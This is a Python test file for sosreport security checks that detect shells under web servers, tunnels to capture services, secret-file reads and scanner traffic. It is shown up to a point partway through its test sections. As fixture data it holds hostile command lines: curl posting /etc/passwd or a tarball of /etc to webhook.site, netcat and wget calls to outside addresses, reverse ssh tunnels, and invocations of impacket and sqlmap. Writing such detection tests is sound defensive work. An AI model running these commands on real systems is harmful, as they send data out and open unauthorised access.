#!/usr/bin/env python3
"""
The sosreport security checks that follow Microsoft Threat Intelligence's report on the ARTEX framework (2026-11-25):
what an automated attack through a web application leaves in a sosreport. On made-up reports and on the mock
sosreport (tests/fixtures/diagnostics-mock), through the real Flask blueprint:

 1. The catalogue: P16, P17 (Processes & Persistence), A9, A10 (SELinux & Audit), W1, W2 (the page Web Access Logs),
    each with its severity and its references as verified (ATT&CK v20.1 ids and names; CIS RHEL 9 6.3.3.8).
 2. The mock: the planted variant trips all six with the names found, the quiet variant passes all six with the same
    benign processes and requests in it; no command line, URL or path of a secret file is in any result.
 3. P16, a shell or tool under a web server or a database: the forms of ps that carry a parent (ps alxwww, ps -elfL,
    the two ps axo captures, one of them without its header line); a chain through shells; what is High and what is
    Medium; what is left out (workers, a piped log of the parent httpd, PostgreSQL's archiver, a Galera state
    transfer); no capture with parents is "not in this sosreport", never a pass.
 4. P17 and suspicious(): every service by the domain its documentation names, look-alikes that are not one, and the
    same list for a cron job (J1), a unit (P7) and rc.local (P9).
 5. P2's tools: the names, the scripts an interpreter runs, ProjectDiscovery's httpx against the Python command of the
    same name.
 6. A9, secret files in the audit log: three kinds within ten minutes by one program; an ssh client's three key files
    are one kind; a hex-encoded name; no PATH record, sos's ausearch capture or no audit log is not judged.
 7. A10, the audit rules on the account files: both forms of a watch, a directory watch, a rule that records writes
    only, the rule files when auditctl -l is not there.
 8. W1 and W2, the web access logs: the thresholds of the burst (100 distinct paths and 50 answers 4xx in one minute,
    query strings not counted), ARTEX's user agents as product tokens, private addresses listed and lower, the log
    formats (combined, common, Debian's vhost prefix, HAProxy), rotated and tailed logs, a format that is not known,
    no log with and without a web server installed; the scan is done once and its memory is bounded.
 9. The pages through /load_tab: Web Access Logs on the shared kinds page, registered with an icon the sidebar maps;
    the buttons of the new checks.

Needs the backend venv (Flask); run-all.sh picks it up as a .test.py. Every name and address is made up.
"""
import gzip
import json
import os
import re
import shutil
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, ".."))
BACKEND = os.path.join(REPO, "backend")
MOCK = os.path.join(HERE, "fixtures", "diagnostics-mock")
sys.path.insert(0, BACKEND)
sys.path.insert(0, MOCK)

from flask import Flask  # noqa: E402

import log_viewer as lv  # noqa: E402
import mock_sos_security  # noqa: E402
import mock_sosreport  # noqa: E402
from parsers.sosreport import _seccheck as sc  # noqa: E402
from parsers.sosreport import sec_checks, sec_jobs, sec_persistence, sec_selinux, sec_web, security  # noqa: E402

WORK = tempfile.mkdtemp(prefix="diag-sos-security-artex-")
results = []
NEW = ("P16", "P17", "A9", "A10", "W1", "W2")
SECRET = mock_sos_security.PLANTED_SECRET


def check(label, ok, detail=""):
    results.append((label, bool(ok)))
    print(("  ok    " if ok else "  FAIL  ") + label + (f": {str(detail)[:1400]}" if detail and not ok else ""))


def write(root, rel, body):
    p = os.path.join(root, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w") as f:
        f.write(body)


def fresh(name, files=None):
    root = os.path.join(WORK, name)
    shutil.rmtree(root, ignore_errors=True)
    write(root, "version.txt", "sosreport: 4.7.0\n")
    for rel, body in (files or {}).items():
        write(root, rel, body)
    return root


def by_id(res):
    return {r["id"]: r for r in res}


def names(res):
    return [i["name"] for i in res["items"]]


def whats(res):
    return " | ".join(i["what"] for i in res["items"])


def client():
    app = Flask(__name__, template_folder=os.path.join(BACKEND, "templates"))
    app.register_blueprint(lv.log_viewer)
    app.secret_key = "diagnostics-sos-security-artex-test"
    return app.test_client()


def post(c, route, directory, tab, sub_tab=None):
    body = {"directory": directory, "report_type": "sosreport", "tab": tab}
    if sub_tab:
        body["sub_tab"] = sub_tab
    r = c.post(route, json=body)
    return r.status_code, (r.get_json() or {})


# ---- made-up process listings: (pid, parent, user, command)
AUX = "USER         PID %CPU %MEM      VSZ    RSS TTY      STAT START   TIME COMMAND\n"
ALX = "F   UID     PID    PPID PRI  NI    VSZ   RSS WCHAN  STAT TTY        TIME COMMAND\n"
ELF = "F S UID          PID    PPID     LWP  C PRI  NI ADDR SZ WCHAN  STIME TTY          TIME CMD\n"


def ps_aux(procs):
    return AUX + "".join(f"{user:<10} {pid:>5}  0.0  0.1    64000   5200 ?        S    03:06   0:01 {cmd}\n" for pid, _pp, user, cmd in procs)


def ps_alx(procs):
    return ALX + "".join(f"4     0 {pid:>7} {ppid:>7}  20   0  64000  5200 -      S    ?          0:01 {cmd}\n" for pid, ppid, _u, cmd in procs)


def ps_elf(procs):
    # ps -elfL repeats a process for each of its threads
    return ELF + "".join(f"4 S {user:<8} {pid:>7} {ppid:>7} {lwp:>7}  0  80   0 - 16000 -      03:06 ?        00:00:01 {cmd}\n" for pid, ppid, user, cmd in procs for lwp in (pid, pid + 1))


def tree(name, procs, aux=True, parents="alx", more=None):
    files = dict(more or {})
    if aux:
        files["sos_commands/process/ps_auxwwwm"] = ps_aux(procs)
    if parents == "alx":
        files["sos_commands/process/ps_alxwww"] = ps_alx(procs)
    elif parents == "elf":
        files["sos_commands/process/ps_-elfL"] = ps_elf(procs)
    elif parents in ("axo", "axo-bare"):
        files["sos_commands/process/ps_axo_pid_ppid_user_group_lwp_nlwp_start_time_comm_cgroup"] = ("" if parents == "axo-bare" else "    PID    PPID USER     GROUP        LWP NLWP START COMMAND         CGROUP\n") + "".join(
            f"{pid:>7} {ppid:>7} {user:<8} {user:<8} {pid:>7}    1 03:06 {os.path.basename(cmd.split()[0]).rstrip(':')[:15]:<15} 0::/system.slice\n" for pid, ppid, user, cmd in procs)
    elif parents == "sched":
        files["sos_commands/process/ps_axo_flags_state_uid_pid_ppid_pgid_sid_cls_pri_psr_addr_sz_wchan_20_lstart_tty_time_cmd"] = (
            "F S   UID     PID    PPID    PGID     SID CLS PRI PSR ADDR    SZ WCHAN                                 STARTED TT           TIME CMD\n" + "".join(
                f"4 S     0 {pid:>7} {ppid:>7} {pid:>7} {pid:>7} TS   19   1 -  16000 -                    Mon Oct 12 03:06:11 2026 ?        00:00:01 {cmd}\n" for pid, ppid, _u, cmd in procs))
    return fresh(name, files)


def p16(root):
    return by_id(sec_persistence.evaluate(root))["P16"]


HTTPD = [(1, 0, "root", "/usr/lib/systemd/systemd"), (100, 1, "root", "/usr/sbin/httpd -DFOREGROUND"), (101, 100, "apache", "/usr/sbin/httpd -DFOREGROUND"), (102, 100, "apache", "/usr/sbin/httpd -DFOREGROUND")]

# ---- made-up access logs
FIREFOX = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"


def hit(client_addr, clock, path, status=200, agent=FIREFOX, day="12/Oct/2026"):
    return f'{client_addr} - - [{day}:{clock} +0000] "GET {path} HTTP/1.1" {status} 512 "-" "{agent}"'


def minute_of(client_addr, minute, paths, errors, agent=FIREFOX, prefix="/p", day="12/Oct/2026"):
    """`paths` requests for distinct paths within one minute, the first `errors` of them answered 404."""
    return [hit(client_addr, f"{minute}:{i * 59 // max(paths, 1):02d}", f"{prefix}{i}?session={SECRET}", 404 if i < errors else 200, agent, day) for i in range(paths)]


def weblog(name, lines, rel="var/log/httpd/access_log", more=None):
    files = {rel: "\n".join(lines) + "\n"}
    files.update(more or {})
    return fresh(name, files)


def web(root):
    return by_id(sec_web.evaluate(root))


# ---- made-up audit events
def event(epoch, serial, exe, name, uid=48, auid=4294967295, ok=True, raw_name=None):
    stamp = f"msg=audit({epoch}.100:{serial})"
    return [f'type=SYSCALL {stamp}: arch=c000003e syscall=257 success={"yes exit=3" if ok else "no exit=-13"} a0=ffffff9c a1=7ffd a2=0 a3=0 items=1 ppid=1 pid={serial} auid={auid} uid={uid} gid={uid} euid={uid} '
            f'tty=(none) ses=4294967295 comm="{exe.rsplit("/", 1)[-1]}" exe="{exe}" subj=system_u:system_r:httpd_t:s0 key="example"',
            f'type=CWD {stamp}: cwd="/srv/customer-acme"',
            f'type=PATH {stamp}: item=0 name={raw_name if raw_name else chr(34) + name + chr(34)} inode=1 dev=fd:00 mode=0100600 ouid=0 ogid=0 rdev=00:00 nametype=NORMAL',
            f'type=PROCTITLE {stamp}: proctitle=636174']


def audit(name, events, more=None, rel="var/log/audit/audit.log"):
    files = {rel: "\n".join(line for e in events for line in e) + "\n"}
    files.update(more or {})
    return fresh(name, files)


def a(root):
    return by_id(sec_selinux.evaluate(root))


T0 = 1791774300

try:
    print("the catalogue")
    C = sc.CHECKS
    check("1. the six checks are in the catalogue on their pages: P16 and P17 on Processes & Persistence, A9 and A10 on SELinux & Audit, W1 and W2 on Web Access Logs, a page of its own",
          all(cid in C for cid in NEW) and [C[c]["area"] for c in NEW] == ["sec_persistence", "sec_persistence", "sec_selinux", "sec_selinux", "sec_web", "sec_web"]
          and sc.AREAS["sec_web"] == "Web Access Logs" and [cid for cid, c in C.items() if c["area"] == "sec_web"] == ["W1", "W2"], [C[c]["area"] for c in NEW if c in C])
    check("1. the severities: a shell under a web server High; a capture service, secret files and a burst Medium; a scanner's user agent and the missing audit rules Low",
          [C[c]["severity"] for c in NEW] == ["High", "Medium", "Medium", "Low", "Low", "Medium"], [C[c]["severity"] for c in NEW])
    check("1. the references as verified in ATT&CK's STIX data (v20.1) and ComplianceAsCode's cis_rhel9.yml",
          C["P16"]["refs"] == ["MITRE ATT&CK T1505.003 (Server Software Component: Web Shell)", "MITRE ATT&CK T1059.004 (Command and Scripting Interpreter: Unix Shell)", "MITRE ATT&CK T1190 (Exploit Public-Facing Application)"]
          and C["P17"]["refs"] == ["MITRE ATT&CK T1102.002 (Web Service: Bidirectional Communication)", "MITRE ATT&CK T1567.004 (Exfiltration Over Web Service: Exfiltration Over Webhook)", "MITRE ATT&CK T1572 (Protocol Tunneling)"]
          and C["A9"]["refs"] == ["MITRE ATT&CK T1552.001 (Unsecured Credentials: Credentials In Files)", "MITRE ATT&CK T1003.008 (OS Credential Dumping: /etc/passwd and /etc/shadow)", "MITRE ATT&CK T1552.004 (Unsecured Credentials: Private Keys)"]
          and C["A10"]["refs"] == ["CIS RHEL 9 Benchmark v2.0.0 6.3.3.8 (Ensure events that modify user/group information are collected)"]
          and C["W1"]["refs"] == ["MITRE ATT&CK T1595.002 (Active Scanning: Vulnerability Scanning)", "MITRE ATT&CK T1595.003 (Active Scanning: Wordlist Scanning)", "MITRE ATT&CK T1190 (Exploit Public-Facing Application)"]
          and C["W2"]["refs"] == ["MITRE ATT&CK T1595.003 (Active Scanning: Wordlist Scanning)", "MITRE ATT&CK T1595.002 (Active Scanning: Vulnerability Scanning)"], {c: C[c]["refs"] for c in NEW})
    check("1. the reference column and the id's hover text", sc.reference_short("A10") == "CIS 6.3.3.8" and sc.reference_short("W2") == "T1595.003, T1595.002"
          and sc.id_hint("W1").startswith("W1 · Jacarium check: Requests from a scanning or attack tool in the web access logs (MITRE ATT&CK T1595.002"), sc.id_hint("W1"))
    check("1. A10 says honestly what its rules record: writes, not reads; A9 that a pass does not show that nothing was read; W1 that a user agent can be changed",
          "records writes" in C["A10"]["more"].lower().replace("the rules record writes", "records writes") and "not that nothing was read" in C["A9"]["more"] and "actors change it" in C["W1"]["more"])

    print("the mock")
    planted, quiet = os.path.join(WORK, "planted", "sosreport-web-01"), os.path.join(WORK, "quiet", "sosreport-web-01")
    mock_sosreport.build(planted)
    mock_sosreport.build(quiet, quiet=True)
    P, Q = by_id(sec_checks.evaluate(planted)), by_id(sec_checks.evaluate(quiet))
    check("2. planted: all six are violations; quiet: all six pass", all(P[c]["verdict"] == "violation" for c in NEW) and all(Q[c]["verdict"] == "pass" for c in NEW),
          ({c: P[c]["verdict"] for c in NEW}, {c: Q[c]["verdict"] for c in NEW}))
    check("2. planted P16 (High): the reverse shell and the shell under an httpd worker, curl through that shell, netcat under a php-fpm pool process, a shell under a PostgreSQL backend, and - Medium, said so - a shell under a JVM",
          names(P["P16"]) == ["bash", "sh", "curl", "ncat", "bash", "sh"] and P["P16"]["severity"] == "High"
          and [i["what"].split(" (pid")[0] for i in P["P16"]["items"]] == ["runs under httpd", "runs under httpd", "runs under httpd", "runs under php-fpm", "runs under postgres", "runs under java"]
          and "through sh" in P["P16"]["items"][2]["what"] and "a database server" in P["P16"]["items"][4]["what"] and "Medium: build servers" in P["P16"]["items"][5]["what"]
          and all("Medium" not in i["what"] for i in P["P16"]["items"][:5]) and P["P16"]["items"][1]["where"] == "sos_commands/process/ps_alxwww", P["P16"]["items"])
    check("2. P16 never lists a worker or what is known to be ordinary - the nginx workers, the php-fpm pool, the PostgreSQL checkpointer and backend, the JVM a JVM started - and counts the piped log of the parent httpd and the archiver's shell, in both variants",
          Q["P16"]["note"].endswith("not listed: 1 a shell of the parent httpd process (a piped log), 1 a shell of PostgreSQL's archiver (archive_command)")
          and P["P16"]["note"].endswith("not listed: 1 a shell of the parent httpd process (a piped log), 1 a shell of PostgreSQL's archiver (archive_command)")
          and not {"nginx", "php-fpm", "postgres", "java", "example-cgi"} & set(names(P["P16"])), (Q["P16"]["note"], P["P16"]["note"]))
    check("2. planted P17 (Medium): curl to webhook.site, ngrok, an ssh tunnel to serveo.net - the service named, never the address; the named Cloudflare tunnel of both variants is not listed",
          names(P["P17"]) == ["curl", "ngrok", "ssh"] and P["P17"]["severity"] == "Medium" and "webhook.site" in P["P17"]["items"][0]["what"] and "serveo.net" in P["P17"]["items"][2]["what"]
          and "3f1c9a52" not in json.dumps(P["P17"]) and "cloudflared" not in json.dumps(P["P17"]), P["P17"]["items"])
    check("2. planted P2: nuclei, impacket's secretsdump.py and NetExec's nxc beside the miner; the Python library's httpx command of both variants is not a tool",
          names(P["P2"]) == ["kdevtmpfsi", "nuclei", "secretsdump.py", "nxc"] and Q["P2"]["verdict"] == "pass", names(P["P2"]))
    check("2. planted A9 (Medium): cat, run by the web server's account without a login uid, on five kinds of secret files within two minutes, three of them refused - the kinds only; usermod, git and the backup of both variants are not listed",
          names(P["A9"]) == ["/usr/bin/cat"] and P["A9"]["items"][0]["what"].startswith("5 kinds of secret files within 10 minutes: .aws/credentials, .env, /etc/shadow, an SSH private key, wp-config.php; 2026-10-12 03:16:40 to 2026-10-12 03:18:10 UTC; 5 recorded accesses, 3 refused; uid 48 (apache), login uid not set")
          and "/var/www" not in json.dumps(P["A9"]) and "/home/user" not in json.dumps(P["A9"]) and "a pass does not show that nothing was read" in Q["A9"]["note"], P["A9"]["items"])
    check("2. planted A10 (Low): none of the five account files is watched (the only rule is never,task); quiet: all five, one by a rule in the -F path= form, and the note says that reads of /etc/shadow are still not recorded",
          names(P["A10"]) == list(sec_selinux.IDENTITY_FILES) and P["A10"]["severity"] == "Low" and Q["A10"]["note"].startswith("5 of 5 account files watched, read from sos_commands/auditd/auditctl_-l")
          and "no rule records reads of /etc/shadow" in Q["A10"]["note"], (names(P["A10"]), Q["A10"]["note"]))
    w1 = P["W1"]["items"]
    check("2. planted W1 (Medium, for ARTEX's own user agent from a public address): the address with artex-enrich/ and norma/ first, sqlmap's, and the Nmap scripts of a private address, said to be private",
          [(i["kind"], i["name"]) for i in w1] == [("ARTEX", mock_sos_security.AGENT_CLIENT), ("sqlmap", mock_sos_security.SQLMAP_CLIENT), ("Nmap Scripting Engine", mock_sos_security.OWN_SCANNER)] and P["W1"]["severity"] == "Medium"
          and w1[0]["what"].startswith("15 requests with ARTEX's default user agent, 12/Oct/2026:03:09:00 +0000 to 12/Oct/2026:03:09:53 +0000; status 200 × 12, 401 × 3")
          and w1[1]["what"].startswith("40 requests with the user agent of sqlmap") and w1[2]["what"].endswith("a private address: a scanner of your own?") and "private" not in w1[0]["what"], w1)
    w2 = P["W2"]["items"]
    check("2. planted W2 (Medium): the same address, two minutes of 160 distinct paths with 152 answers 404 or 403 each, under an ordinary tool's user agent",
          names(P["W2"]) == [mock_sos_security.AGENT_CLIENT] and w2[0]["what"] == "2 minutes with 100 or more distinct paths and 50 or more 4xx answers: up to 160 paths a minute, 320 requests, 304 of them 4xx; "
          "12/Oct/2026:03:11 to 12/Oct/2026:03:12; status 404 × 278, 403 × 26, 200 × 16" and P["W2"]["severity"] == "Medium", w2)
    check("2. quiet W1 and W2 pass over the same ordinary traffic: a browser, the monitoring probe on a private address (600 requests, one path), a crawler with 130 paths in a minute that were all answered, a client with 80 answers 404 on three paths",
          Q["W1"]["verdict"] == "pass" and Q["W2"]["verdict"] == "pass" and Q["W2"]["note"].startswith("897 requests in var/log/httpd/access_log, var/log/httpd/ssl_access_log and 1 more, 12/Oct/2026:03:05:00 +0000 to 12/Oct/2026:03:24:30 +0000")
          and not {mock_sos_security.PROBE, mock_sos_security.CRAWLER, mock_sos_security.BROKEN_CLIENT, mock_sos_security.BROWSER} & set(names(P["W1"]) + names(P["W2"])), Q["W2"]["note"])
    dumped = json.dumps([sec_persistence.parse(planted), sec_selinux.parse(planted), sec_web.parse(planted), sec_checks.parse(planted), security.parse(planted),
                         sec_web.findings(planted), sec_persistence.findings(planted), sec_selinux.findings(planted)])
    check("2. no secret: the planted value (in a command line, in the query strings of the access log), a requested path, a query string and the address of the capture service are in no page's data or Findings",
          SECRET not in dumped and "guess-" not in dumped and "token=" not in dumped and "item.php" not in dumped and "uname -a" not in dumped and "3f1c9a52" not in dumped and "svc-backup" not in dumped)

    print("P16: under a web server or a database")
    shell = HTTPD + [(200, 101, "apache", "sh -c id")]
    for form in ("alx", "elf", "axo", "axo-bare", "sched"):
        r = p16(tree("p16-" + form, shell, parents=form))
        check(f"3. the parent is read from {form}: the shell under an httpd worker is listed, High", r["verdict"] == "violation" and names(r) == ["sh"] and r["severity"] == "High" and "runs under httpd (pid 101), a web server (pid 200, user apache)" in r["items"][0]["what"],
              (r.get("items"), r.get("note"), r.get("what")))
    r = p16(tree("p16-only-parents", shell, aux=False))
    check("3. without ps aux the capture's own command lines serve, and the note says so", names(r) == ["sh"] and "user uid 0" in r["items"][0]["what"] and "no ps aux beside it" in r["note"], (r["items"], r["note"]))
    r = p16(tree("p16-names-only", shell, aux=False, parents="axo"))
    check("3. a capture that shows only names (ps axo ... comm) still finds the shell", names(r) == ["sh"] and r["severity"] == "High", r["items"])
    r = p16(tree("p16-none", shell, parents=""))
    check("3. no capture with parent PIDs: not judged, the ps forms looked for named - never a pass",
          r["verdict"] == "missing" and r["what"] == "No process listing with parent PIDs in this sosreport" and "sos_commands/process/ps_alxwww" in r["looked"] and "sos_commands/process/ps_-elfL" in r["looked"]
          and any(x.startswith("sos_commands/process/ps_axo_flags_state_uid_pid_ppid") for x in r["looked"]), r)
    r = p16(tree("p16-empty-capture", shell, parents="axo", more={"sos_commands/process/ps_alxwww": "", "sos_commands/process/ps_-elfL": ""}))
    check("3. an empty capture is passed over for the next one that has parents", names(r) == ["sh"] and r["items"][0]["where"].endswith("comm_cgroup"), r["items"])
    workers = HTTPD + [(300, 1, "root", "nginx: master process /usr/sbin/nginx"), (301, 300, "nginx", "nginx: worker process"), (310, 1, "root", "php-fpm: master process (/etc/php-fpm.conf)"),
                       (311, 310, "apache", "php-fpm: pool www"), (320, 1, "postgres", "/usr/bin/postgres -D /var/lib/pgsql/data"), (321, 320, "postgres", "postgres: app appdb 192.0.2.44(51234) idle"),
                       (330, 1, "svc", "/usr/bin/java -jar /opt/example/app.jar"), (331, 330, "svc", "/usr/bin/java -cp /opt/example/x.jar example.Worker"), (340, 1, "svc", "node /srv/app/server.js"),
                       (341, 340, "svc", "node /srv/app/worker.js"), (350, 1, "mysql", "/usr/libexec/mysqld --basedir=/usr"), (360, 101, "apache", "/var/www/cgi-bin/example-cgi"),
                       (370, 1, "root", "/usr/sbin/crond -n"), (371, 370, "root", "/bin/sh -c /usr/local/bin/example-job"), (380, 1, "user", "-bash"), (381, 380, "user", "curl https://www.example.com/")]
    r = p16(tree("p16-workers", workers))
    check("3. workers and ordinary children pass: an nginx worker under its master, a php-fpm pool process, a PostgreSQL backend, a JVM under a JVM, node under node, a CGI program under httpd, cron's shell, a user's curl",
          r["verdict"] == "pass" and r["note"] == "20 processes with their parents in sos_commands/process/ps_alxwww", (r["items"], r["note"]))
    graded = workers + [(400, 301, "nginx", "bash -c id"), (401, 311, "apache", "wget http://203.0.113.66/x"), (402, 350, "mysql", "sh -c id"), (403, 101, "apache", "/usr/bin/perl /var/www/cgi-bin/report.pl"),
                        (404, 101, "apache", "/usr/bin/python3.11 /var/www/cgi-bin/report.py"), (405, 340, "svc", "sh -c npm run build"), (406, 1, "svc", "php /srv/app/artisan schedule:run"),
                        (407, 406, "svc", "sh -c php artisan inspire"), (408, 321, "postgres", "nc 203.0.113.66 9001"), (409, 101, "apache", "ruby /var/www/cgi-bin/x.rb")]
    r = p16(tree("p16-graded", graded))
    got = {i["name"] + "@" + re.search(r"under (\S+)", i["what"]).group(1): "Medium" if "; Medium:" in i["what"] else "High" for i in r["items"]}
    check("3. High: a shell under nginx, wget under php-fpm, a shell under mysqld, netcat under a PostgreSQL backend; Medium, with the reason: perl and python3 under httpd (CGI), a shell under node and under the php command line; not listed: ruby (not a tool the report names)",
          got == {"bash@nginx": "High", "wget@php-fpm": "High", "sh@mysqld": "High", "nc@postgres": "High", "perl@httpd": "Medium", "python3.11@httpd": "Medium", "sh@node": "Medium", "sh@php": "Medium"} and r["severity"] == "High"
          and "CGI scripts and hooks run this way" in whats(r) and "build servers, schedulers and frameworks" in whats(r), got)
    r = p16(tree("p16-medium-only", workers + [(405, 340, "svc", "sh -c npm run build")]))
    check("3. only Medium items: the check is Medium", r["verdict"] == "violation" and r["severity"] == "Medium", r["severity"])
    chain = HTTPD + [(500, 102, "apache", "sh -c sudo -n bash"), (501, 500, "root", "sudo -n bash"), (502, 501, "root", "bash"), (503, 502, "root", "wget -q http://203.0.113.66/a -O /root/a"),
                     (510, 102, "apache", "/var/www/cgi-bin/example-cgi"), (511, 510, "apache", "sh -c date")]
    r = p16(tree("p16-chain", chain))
    check("3. a chain through shells and sudo reaches the web server (the path is shown, innermost last); a shell under a program that is not a shell does not",
          names(r) == ["sh", "bash", "wget"] and "through sh > sudo > bash (pid 503" in r["items"][2]["what"] and "through sh > sudo (pid 502" in r["items"][1]["what"] and "511" not in whats(r), r["items"])
    left = HTTPD + [(600, 100, "root", "sh -c /usr/sbin/rotatelogs /var/log/httpd/a_log 86400"), (601, 101, "apache", "sh -c /usr/sbin/rotatelogs /var/log/httpd/a_log 86400"),
                    (610, 1, "postgres", "/usr/bin/postgres -D /var/lib/pgsql/data"), (611, 610, "postgres", "postgres: archiver"), (612, 611, "postgres", "sh -c cp pg_wal/1 /mnt/a/1"),
                    (613, 610, "postgres", "postgres: startup recovering 000000010000000200000001"), (614, 613, "postgres", "sh -c cp /mnt/a/1 pg_wal/1"),
                    (620, 1, "mysql", "/usr/sbin/mariadbd --wsrep_start_position=0"), (621, 620, "mysql", "sh -c wsrep_sst_rsync --role donor"), (622, 620, "mysql", "bash /usr/bin/wsrep_sst_mariabackup --role joiner"),
                    (623, 620, "mysql", "sh -c id")]
    r = p16(tree("p16-left-out", left))
    check("3. left out and counted: a shell of the parent httpd (a piped log), the archiver's shell, the Galera state transfer scripts - but the same shell under an httpd worker, a shell of PostgreSQL's startup process and any other shell under mariadbd are listed",
          sorted(re.search(r"pid (\d+), user", i["what"]).group(1) for i in r["items"]) == ["601", "614", "623"]
          and r["note"].endswith("not listed: 1 a shell of the parent httpd process (a piped log), 1 a shell of PostgreSQL's archiver (archive_command), 2 a Galera state transfer script"), (r["items"], r["note"]))
    r = p16(tree("p16-no-cmdline", HTTPD + [(700, 101, "apache", f"bash -c curl -H Authorization:{SECRET} http://203.0.113.66/")]))
    check("3. a process is named by its program: no argument of its command line is in the result", names(r) == ["bash"] and SECRET not in json.dumps(r) and "Authorization" not in json.dumps(r), r["items"])
    loop = [(1, 0, "root", "/usr/lib/systemd/systemd"), (800, 801, "x", "sh"), (801, 800, "x", "bash")]
    check("3. a listing whose parents form a loop (pids reused while ps ran) ends", p16(tree("p16-loop", loop))["verdict"] == "pass")

    print("P17 and suspicious()")
    yes = {"curl -s https://webhook.site/0a1b2c3d": "webhook.site", "wget -qO- http://eo1abc.m.pipedream.net/x": "RequestBin", "curl https://example-test.requestcatcher.com/a": "requestcatcher.com",
           "curl http://c23b2la0kl1krjcrdj10.oast.pro": "Interactsh", "nslookup abc.oast.fun": "Interactsh", "curl http://x.burpcollaborator.net": "Burp Collaborator", "curl https://abc123.oastify.com/": "Burp Collaborator",
           "curl https://ab12-203-0-113-9.ngrok-free.app/s.sh": "ngrok tunnel", "curl https://example.ngrok.io/": "ngrok tunnel", "/usr/local/bin/ngrok tcp 22": "runs ngrok", "ngrok http 8080": "runs ngrok",
           "curl https://random-words-here.trycloudflare.com/x": "trycloudflare.com", "cloudflared tunnel --url http://localhost:8080": "cloudflared tunnel --url", "/usr/bin/cloudflared --no-autoupdate tunnel --url=http://127.0.0.1:3000": "cloudflared tunnel --url",
           "ssh -R 80:localhost:3000 serveo.net": "serveo.net", "ssh -R 80:localhost:8080 nokey@localhost.run": "localhost.run", "curl -d @/etc/passwd WEBHOOK.SITE/abc": "webhook.site"}
    bad = {c: sec_persistence.capture_service(c) for c, word in yes.items() if word not in sec_persistence.capture_service(c)}
    check("4. every service by the domain its documentation names: webhook.site, Pipedream's RequestBin, requestcatcher.com, Interactsh's oast.* servers, Burp Collaborator, ngrok's domains and program, Cloudflare quick tunnels, serveo.net, localhost.run", not bad, bad)
    no = ["curl https://www.example.com/docs/webhook.site.html", "curl https://notwebhook.site/", "curl https://webhook.sitemap.example/", "cloudflared tunnel run example-tunnel", "cloudflared tunnel --config /etc/cloudflared/config.yml run",
          "tail -f /var/log/ngrok.log", "curl https://toast.pro.example.com/", "curl https://oast.pro.example.com/", "ssh -R 80:localhost:80 serveo.network.example", "/usr/bin/python3 -m http.server", "curl https://pipedream.net.example.org/"]
    got = {c: sec_persistence.capture_service(c) for c in no if sec_persistence.capture_service(c)}
    check("4. not one: a path or a longer name that only contains the words, a named Cloudflare tunnel (cloudflared tunnel run), a log file called ngrok", not got, got)
    jobs = fresh("p17-jobs", {"etc/crontab": "SHELL=/bin/bash\n",
                              "etc/cron.d/example-notify": f"*/5 * * * * root tar cz /etc | curl -s --data-binary @- https://webhook.site/5c1e?k={SECRET}\n0 3 * * * root /usr/sbin/logrotate /etc/logrotate.conf\n",
                              "etc/systemd/system/example-tunnel.service": "[Service]\nExecStart=/usr/local/bin/cloudflared tunnel --url http://localhost:8080\n",
                              "etc/systemd/system/example-named.service": "[Service]\nExecStart=/usr/local/bin/cloudflared tunnel run prod\n",
                              "etc/rc.d/rc.local": "#!/bin/bash\ntouch /var/lock/subsys/local\nssh -fN -R 80:localhost:8080 serveo.net\n"})
    J, PP = by_id(sec_jobs.evaluate(jobs)), by_id(sec_persistence.evaluate(jobs))
    check("4. the same list makes a cron job suspicious (J1), a unit (P7) and a line of rc.local (P9, raised to High) - the service named, the address and the command line never",
          J["J1"]["verdict"] == "violation" and "webhook.site" in whats(J["J1"]) and len(J["J1"]["items"]) == 1
          and names(PP["P7"]) == ["example-tunnel.service"] and "cloudflared tunnel --url" in whats(PP["P7"])
          and PP["P9"]["severity"] == "High" and "serveo.net" in whats(PP["P9"]) and SECRET not in json.dumps([J, PP]) and "5c1e" not in json.dumps([J, PP]), (J["J1"]["items"], PP["P7"]["items"], PP["P9"]["items"]))
    r = by_id(sec_persistence.evaluate(fresh("p17-no-ps")))["P17"]
    check("4. P17 without a process listing: not judged, the listing named", r["verdict"] == "missing" and "sos_commands/process/ps_auxwwwm" in r["looked"], r)

    print("P2: more tools")
    tools = {"nuclei -u https://example.com": "nuclei", "/root/go/bin/subfinder -d example.com": "subfinder", "katana -u https://example.com": "katana", "naabu -host 192.0.2.1": "naabu",
             "ffuf -w words.txt -u https://example.com/FUZZ": "ffuf", "gobuster dir -u https://example.com": "gobuster", "feroxbuster -u https://example.com": "feroxbuster", "wfuzz -c -z file,w.txt https://example.com/FUZZ": "wfuzz",
             "hashcat -m 1000 h.txt w.txt": "hashcat", "john --wordlist=w.txt h.txt": "john", "ncrack -p 22 192.0.2.1": "ncrack", "./kerbrute_linux_amd64 userenum -d example.test u.txt": "kerbrute_linux_amd64",
             "kerbrute passwordspray u.txt x": "kerbrute", "/opt/artex/artex -addr :8787 -proxy :8788": "artex", "responder -I eth0": "responder",
             "/usr/bin/python3 /usr/bin/dirsearch -u https://example.com": "dirsearch", "python3 dirsearch.py -u https://example.com": "dirsearch.py", "perl nikto.pl -h example.com": "nikto.pl", "/usr/bin/perl /usr/bin/nikto -h example.com": "nikto",
             "python3 Responder.py -I eth0 -v": "responder.py", "/usr/bin/python3 /usr/local/bin/nxc smb 192.0.2.0/24": "nxc", "python3 /usr/local/bin/netexec ldap dc": "netexec", "/usr/bin/python3 /usr/bin/crackmapexec smb x": "crackmapexec",
             "python3 /opt/impacket/examples/secretsdump.py a/b@192.0.2.5": "secretsdump.py", "python3 psexec.py a/b@192.0.2.5": "psexec.py", "python3 -u /opt/impacket/examples/GetUserSPNs.py a/b": "getuserspns.py",
             "python3 ntlmrelayx.py -tf t.txt": "ntlmrelayx.py", "httpx -l hosts.txt -silent -status-code": "httpx", "/root/go/bin/httpx -title -tech-detect": "httpx", "sqlmap -u https://example.com/?id=1": "sqlmap",
             "python3 /usr/share/sqlmap/sqlmap.py -u x": ""}
    got = {c: sec_persistence.attack_tool(c) for c in tools}
    check("5. the tools by the names their projects build or install, the scripts an interpreter runs (impacket's, nikto.pl, dirsearch, Responder.py, NetExec's and CrackMapExec's console scripts), kerbrute's release names, ARTEX itself",
          got == tools, {c: v for c, v in got.items() if v != tools[c]})
